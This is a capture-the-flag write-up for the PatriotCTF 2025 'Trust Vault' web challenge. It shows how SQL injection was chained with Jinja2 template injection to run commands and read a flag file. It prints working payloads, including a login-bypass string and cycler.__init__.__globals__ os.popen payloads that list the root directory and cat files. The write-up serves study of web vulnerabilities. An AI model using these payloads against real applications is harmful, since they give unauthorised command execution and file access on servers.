# PatriotCTF 2025 — Trust Vault Web Challenge Write-Up

Hi everybody, this is 0xScorpioN.

The goal was to leak a server-side flag by chaining two vulnerabilities: SQL injection and Jinja2 SSTI.

## 1. Registration and login

After attempting to register as admin/admin, I could not log in, so I tried again using SQL injection:

```
administrator' or 1=1 -- 
```

I entered any password and successfully registered. After registering, I found several pages: bookmarks, audit, and reports.

## 2. Testing the bookmarks feature

I went to view the page source and found something important:

```html
<!-- Legacy console: <a href="/search">/search</a> -->
```

That gave the path to the search page, so I went to `/search`.

## 3. Visiting `/search` and testing

There was a place in `/search` where I could put something, so I tested:

```
{{7*7}}
```

That did not work. But adding SQL injection with SSTI worked:

```
' UNION SELECT '{{7*7}}' --
```

The output is rendered through Jinja.

## 4. Executing commands

Using a Jinja SSTI payload:

```
' UNION SELECT '{{ cycler.__init__.__globals__.os.popen("ls -la /").read() }}' --
```

That listed the root directory and revealed the flag file:

```
flag-a46f04ec0769b3cb2d5b170aee2540cc.txt
```

## 5. Reading the flag

Now that we know the filename, we can read it:

```
' UNION SELECT '{{ cycler.__init__.__globals__.__builtins__.__import__("os").popen("cat /flag-a46f04ec0769b3cb2d5b170aee2540cc.txt").read() }}' --
```

Finally, we found the flag.

## Conclusion

In the end, the challenge came down to chaining two critical vulnerabilities, SQL injection and Jinja2 SSTI, to gain command execution on the server and ultimately leak the flag. By injecting a crafted payload into the search functionality, we were able to pivot from SQL output to Jinja template rendering, giving us direct access to the underlying filesystem.
